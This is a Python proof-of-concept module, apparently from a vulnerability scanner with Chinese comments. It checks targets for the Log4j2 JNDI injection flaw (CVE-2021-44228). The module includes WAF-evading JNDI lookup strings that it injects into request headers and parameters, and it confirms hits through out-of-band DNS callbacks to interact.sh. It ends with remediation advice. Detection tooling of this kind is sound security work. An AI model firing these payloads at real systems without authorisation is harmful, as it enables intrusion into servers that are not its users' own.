"""
Apache Log4j2 RCE (CVE-2021-44228) POC
支持 interact.sh 自动 DNSLog 验证
"""
import random
import time
import urllib.parse
import asyncio

from modules.poc.base import BasePOC, ScanResult
from core.config import SEVERITY_CRITICAL


class Log4j2RCEPOC(BasePOC):
    tags = ["java", "log4j", "rce"]
    name = "Apache Log4j2 RCE (CVE-2021-44228)"
    severity = SEVERITY_CRITICAL
    category = "远程代码执行(RCE)"

    # interact.sh API（免费，无需注册）
    INTERACT_SH_REGISTER = "https://interact.sh/api/register"
    INTERACT_SH_POLL = "https://interact.sh/api/poll?id={id}"

    # JNDI payload 模板（绕过 WAF 的变体）
    JNDI_PAYLOADS = [
        # 基础 payload
        "${{jndi:ldap://{{rand}}.{{domain}}/exploit}}",
        # 绕过 WAF：用 ${{{::-}}} 做字符串拼接
        "${{{::-j}}}${{{::-n}}}${{{::-d}}}${{{::-i}}}:${{{::-l}}}${{{::-d}}}${{{::-a}}}${{{::-p}}}://{{rand}}.{{domain}}/a}}",
        # 大小写混淆
        "${{{JnDi:lDaP://{{rand}}.{{domain}}/a}}",
    ]

    # 常见注入点（Header / GET参数）
    INJECTION_POINTS = [
        ("header", "User-Agent", "{{payload}}"),
        ("header", "Referer", "{{payload}}"),
        ("header", "X-Forwarded-For", "{{payload}}"),
        ("header", "Cookie", "session={{payload}}"),
        ("param", "q", "{{payload}}"),
        ("param", "id", "{{payload}}"),
    ]

    async def check(self):
        """
        Log4j2 RCE (CVE-2021-44228) 检测

        检测原理：
        1. 优先使用内置 OOB 反连平台（如果启用）
        2. 否则使用 interact.sh 自动 DNSLog
        3. 构造 JNDI payload 发送到常见注入点
        4. 等待后轮询是否有来自目标的 DNS 查询记录
        5. 有记录 = 漏洞存在（高危）
        """
        target_host = self.target.url.split("//")[-1].rstrip("/")

        # 优先使用内置 OOB 平台
        if self.http.oob:
            return await self._check_oob(target_host)

        # 回退到 interact.sh
        domain, interact_id = await self._get_dnslog_domain()
        if not domain:
            self.logger.log(
                "[Log4j2] 未配置 DNSLOG_DOMAIN，且 interact.sh 注册失败，跳过检测。"
                "请设置 DNSLOG_DOMAIN 环境变量或确保可访问 interact.sh。"
            )
            return None

        self.logger.log(f"[Log4j2] 使用 DNSLog 域名: {domain}")

        # 发送 payload
        for payload_template in self.JNDI_PAYLOADS[:2]:
            rand = "".join(random.choices("abcdefghijklmnopqrstuvwxyz0123456789", k=8))
            payload = payload_template.replace("{{rand}}", rand).replace("{{domain}}", domain)
            encoded_payload = urllib.parse.quote(payload)

            for inj_type, name, value_tpl in self.INJECTION_POINTS[:4]:
                value = value_tpl.replace("{{payload}}", payload)
                try:
                    if inj_type == "header":
                        headers = {name: value}
                        resp = await self.http.get(self.target.url, headers=headers)
                    else:
                        test_url = f"{self.target.url}?{name}={encoded_payload}"
                        resp = await self.http.get(test_url)

                    await asyncio.sleep(2)

                except Exception:
                    continue

        if interact_id:
            self.logger.log("[Log4j2] 等待 5 秒后查询 DNSLog 记录...")
            await asyncio.sleep(5)
            await self._poll_interact_sh(interact_id, target_host)
        else:
            self.logger.log(
                f"[Log4j2] 检测完成。请访问 DNSLog 平台（{domain}）"
                f"查看是否有来自 {target_host} 的 DNS 查询记录。"
            )

        return None

    async def _check_oob(self, target_host: str):
        """使用内置 OOB 平台检测 Log4j2"""
        oob = self.http.oob
        token = oob.generate_token(prefix="log4j")
        await oob.register(token, ttl=120)

        domain = oob.get_dns_domain(token)
        self.logger.log(f"[Log4j2] OOB 检测: token={token}, domain={domain}")

        # JNDI payload（OOB域名）
        jndi_payloads = [
            f"${{jndi:ldap://{domain}/a}}",
            f"${{jndi:dns://{domain}/a}}",
            f"${{jndi:rmi://{domain}/a}}",
        ]

        for payload in jndi_payloads:
            encoded = urllib.parse.quote(payload)
            for inj_type, name, value_tpl in self.INJECTION_POINTS[:4]:
                value = value_tpl.replace("{{payload}}", payload)
                try:
                    if inj_type == "header":
                        await self.http.get(self.target.url, headers={name: value})
                    else:
                        await self.http.get(f"{self.target.url}?{name}={encoded}")
                except Exception:
                    continue

        # 轮询等待回调（最多30秒）
        self.logger.log("[Log4j2] 等待 OOB 回调 (最多30s)...")
        entry = await oob.poll(token, timeout=30, interval=2)

        if entry and entry.hit_count > 0:
            records = entry.records
            sources = ", ".join(set(r.source_ip for r in records))
            protocols = ", ".join(set(r.protocol for r in records))
            self.logger.add_result(ScanResult(
                module="漏洞扫描",
                name=self.name,
                severity=self.severity,
                target=self.target.url,
                detail=f"目标 {target_host} 存在 Log4j2 RCE 漏洞（CVE-2021-44228）",
                evidence=f"OOB 收到来自 {sources} 的回调（协议: {protocols}），"
                         f"命中 {entry.hit_count} 次。Token: {token}",
                solution="1. 升级 Log4j2 到 2.17.1 及以上版本\n"
                        "2. 设置 log4j2.formatMsgNoLookups=true\n"
                        "3. 在 JVM 参数中添加 -Dlog4j2.formatMsgNoLookups=true\n"
                        "4. 使用 WAF 规则拦截含有 JNDI 的请求"
            ))
            return True
        else:
            self.logger.log("[Log4j2] OOB 未收到回调（可能不存在漏洞）")
            return None

    async def _get_dnslog_domain(self):
        """获取 DNSLog 域名，优先环境变量，其次 interact.sh 自动注册"""
        import os
        env_domain = os.environ.get("DNSLOG_DOMAIN", "")
        if env_domain:
            return env_domain, None

        # 尝试 interact.sh 自动注册（通过 run_in_executor 执行同步请求）
        try:
            loop = asyncio.get_event_loop()
            result = await loop.run_in_executor(None, self._register_interact_sh)
            if result:
                return result
        except Exception as e:
            self.logger.log(f"[Log4j2] interact.sh 注册失败: {e}")

        return None, None

    def _register_interact_sh(self):
        """同步注册 interact.sh，返回 (domain, id) 或 (None, None)"""
        try:
            import requests
            resp = requests.get(self.INTERACT_SH_REGISTER, timeout=10)
            if resp.status_code == 200:
                data = resp.json()
                domain = data.get("domain", "")
                id_ = data.get("id", "")
                if domain:
                    return domain, id_
        except Exception:
            pass
        return None, None

    async def _poll_interact_sh(self, interact_id, target_host):
        """轮询 interact.sh 查看是否有来自目标的 DNS 查询"""
        def _do_poll():
            try:
                import requests
                url = self.INTERACT_SH_POLL.format(id=interact_id)
                resp = requests.get(url, timeout=10)
                if resp.status_code == 200:
                    data = resp.json()
                    interactions = data.get("data", [])
                    for item in interactions:
                        from_ = item.get("from", "")
                        type_ = item.get("type", "")
                        if type_ in ("dns", "dns-a") and from_:
                            return item
                return None
            except Exception:
                return None

        loop = asyncio.get_event_loop()
        result = await loop.run_in_executor(None, _do_poll)

        if result:
            from_ = result.get("from", "")
            type_ = result.get("type", "")
            self.logger.add_result(ScanResult(
                module="漏洞扫描",
                name=self.name,
                severity=self.severity,
                target=self.target.url,
                detail=f"目标 {target_host} 存在 Log4j2 RCE 漏洞（CVE-2021-44228）",
                evidence=f"interact.sh 收到来自 {from_} 的 DNS 查询（类型: {type_}）",
                solution="1. 升级 Log4j2 到 2.17.1 及以上版本\n"
                        "2. 设置 log4j2.formatMsgNoLookups=true\n"
                        "3. 在 JVM 参数中添加 -Dlog4j2.formatMsgNoLookups=true\n"
                        "4. 使用 WAF 规则拦截含有 JNDI 的请求"
            ))
        else:
            self.logger.log("[Log4j2] 未检测到 DNS 查询记录（可能不存在漏洞，或 payload 未触发）")